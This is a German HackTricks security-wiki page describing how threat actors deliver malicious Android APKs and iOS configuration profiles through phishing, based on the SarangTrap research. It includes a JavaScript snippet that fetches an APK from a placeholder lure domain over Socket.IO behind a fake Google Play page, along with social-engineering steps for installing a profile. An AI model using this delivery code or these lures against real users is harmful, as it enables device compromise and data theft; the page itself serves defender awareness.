# <span class="translation-source-anchor" id="mobile-phishing--malicious-app-distribution-android--ios"></span>Mobiles Phishing und Verbreitung schädlicher Apps (Android und iOS)

{{#include ../../banners/hacktricks-training.md}}

> [!INFO]
> Diese Seite behandelt Techniken, mit denen Bedrohungsakteure **schädliche Android-APK-Dateien** und **iOS-Konfigurationsprofile für Mobilgeräte** über Phishing (SEO, Social Engineering, gefälschte Stores, Dating-Apps, usw.) 
> Die Informationen basieren auf der von Zimperium zLabs (2025) aufgedeckten SarangTrap-Kampagne und weiteren öffentlichen Untersuchungen.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="attack-flow"></span>Angriffsablauf

1. **SEO-/Phishing-Infrastruktur**
   * Dutzende ähnlich aussehende Domains registrieren (Dating, Cloud-Freigaben, Fahrdienst usw.).  
     – Lokale Suchbegriffe und Emojis im `<title>`-Element verwenden, um bei Google ein höheres Ranking zu erzielen.  
     – Sowohl Android- (*`.apk`* ) als auch iOS-Installationsanleitungen auf derselben Landingpage bereitstellen.
2. **Download der ersten Stufe**
   * Android: direkter Link zu einer *nicht signierten* APK oder einer APK aus einem „Drittanbieter-Store“.  
   * iOS: `itms-services://` oder ein einfacher HTTPS-Link zu einem schädlichen **mobileconfig** -Profil (siehe unten).
3. **Verhalten von Android nach der Installation**
   * C2-gesteuerte Ausführung, Missbrauch von Berechtigungen, Umgehung von Dropper-Schutzmaßnahmen, Datensammlung im Hintergrund und anderes Malware-Verhalten nach der Installation werden auf der nachfolgenden Spezialseite zu Android-Malware und Post-Exploitation behandelt.
4. **iOS-Zustelltechnik**
   * Ein einzelnes **Konfigurationsprofil für Mobilgeräte** kann `PayloadType=com.apple.sharedlicenses`, `com.apple.managedConfiguration` usw. anfordern, um das Gerät in eine „MDM“-ähnliche Verwaltung einzubinden.  
   * Anweisungen zum Social Engineering:
     1. Einstellungen öffnen ➜ *Profil geladen*.
     2. Dreimal auf *Installieren* tippen (Screenshots auf der Phishing-Seite).  
     3. Dem nicht signierten Profil vertrauen ➜ der Angreifer erhält Zugriff auf *Kontakte* und *Fotos* , ohne dass eine App-Store-Prüfung stattfindet.
5. **iOS-Web-Clip-Payload (Phishing-App-Symbol)**
   * `com.apple.webClip.managed`-Payloads können **eine Phishing-URL auf dem Home-Bildschirm anheften** und mit einem Marken-Symbol bzw. -Namen versehen.
   * Web-Clips können im **Vollbildmodus** ausgeführt werden (blenden die Browseroberfläche aus) und als **nicht entfernbar** markiert sein. Dadurch muss das Opfer das Profil löschen, um das Symbol zu entfernen.<sup>[[3]](#references)</sup>
6. **Netzwerkschicht**
   * Unverschlüsseltes HTTP, oft auf Port 80, mit einem HOST-Header wie `api.<phishingdomain>.com`.
   * `User-Agent: Dalvik/2.1.0 (Linux; U; Android 13; Pixel 6 Build/TQ3A.230805.001)` (kein TLS → leicht zu erkennen).

## <span class="translation-source-anchor" id="android-malware-post-exploitation"></span>Android-Malware nach der Ausführung

Zu Android-Malware-Techniken nach der Installation wie C2, dem Missbrauch von Bedienungshilfen, Overlays, ATS-Automatisierung, gestaffeltem DEX-Laden, Premium-SMS und Persistenz siehe:

{{#ref}}
../basic-forensic-methodology/android-malware-post-exploitation.md
{{#endref}}

## <span class="translation-source-anchor" id="socketiowebsocket-based-apk-smuggling--fake-google-play-pages"></span>APK-Schmuggel über Socket.IO/WebSocket + gefälschte Google-Play-Seiten

Angreifer ersetzen statische APK-Links zunehmend durch einen in Google-Play-Lookalikes eingebetteten Socket.IO/WebSocket-Kanal. Dadurch wird die Payload-URL verschleiert, URL-/Dateiendungsfilter werden umgangen und ein realistischer Installationsablauf bleibt erhalten.<sup>[[2]](#references)[[4]](#references)</sup>

Typischer, in freier Wildbahn beobachteter Client-Ablauf:

<details>
<summary>Gefälschter Play-Downloader über Socket.IO (JavaScript)</summary>

```javascript
// Open Socket.IO channel and request payload
const socket = io("wss://<lure-domain>/ws", { transports: ["websocket"] });
socket.emit("startDownload", { app: "com.example.app" });

// Accumulate binary chunks and drive fake Play progress UI
const chunks = [];
socket.on("chunk", (chunk) => chunks.push(chunk));
socket.on("downloadProgress", (p) => updateProgressBar(p));

// Assemble APK client‑side and trigger browser save dialog
socket.on("downloadComplete", () => {
  const blob = new Blob(chunks, { type: "application/vnd.android.package-archive" });
  const url = URL.createObjectURL(blob);
  const a = document.createElement("a");
  a.href = url; a.download = "app.apk"; a.style.display = "none";
  document.body.appendChild(a); a.click();
});
```

</details>

Warum einfache Schutzmaßnahmen umgangen werden:
- Es wird keine statische APK-URL offengelegt; die Payload wird aus WebSocket-Frames im Arbeitsspeicher rekonstruiert.
- URL-/MIME-/Dateiendungsfilter, die direkte .apk-Antworten blockieren, übersehen möglicherweise Binärdaten, die über WebSockets/Socket.IO getunnelt werden.
- Crawler und URL-Sandboxen, die keine WebSockets ausführen, rufen die Payload nicht ab.

Siehe auch: WebSocket-Techniken und -Tools:

{{#ref}}
../../pentesting-web/websocket-attacks.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Die dunkle Seite der Romantik: Erpressungskampagne SarangTrap](https://zimperium.com/blog/the-dark-side-of-romance-sarangtrap-extortion-campaign)
- [2] [Socket.IO](https://socket.io)
- [3] [Payload-Einstellungen für Web Clips auf Apple-Geräten](https://support.apple.com/guide/deployment/web-clips-payload-settings-depbc7c7808/web)
- [4] [Banking-Trojaner zielt auf Android-Nutzer in Indonesien und Vietnam](https://dti.domaintools.com/banker-trojan-targeting-indonesian-and-vietnamese-android-users/)

{{#include ../../banners/hacktricks-training.md}}
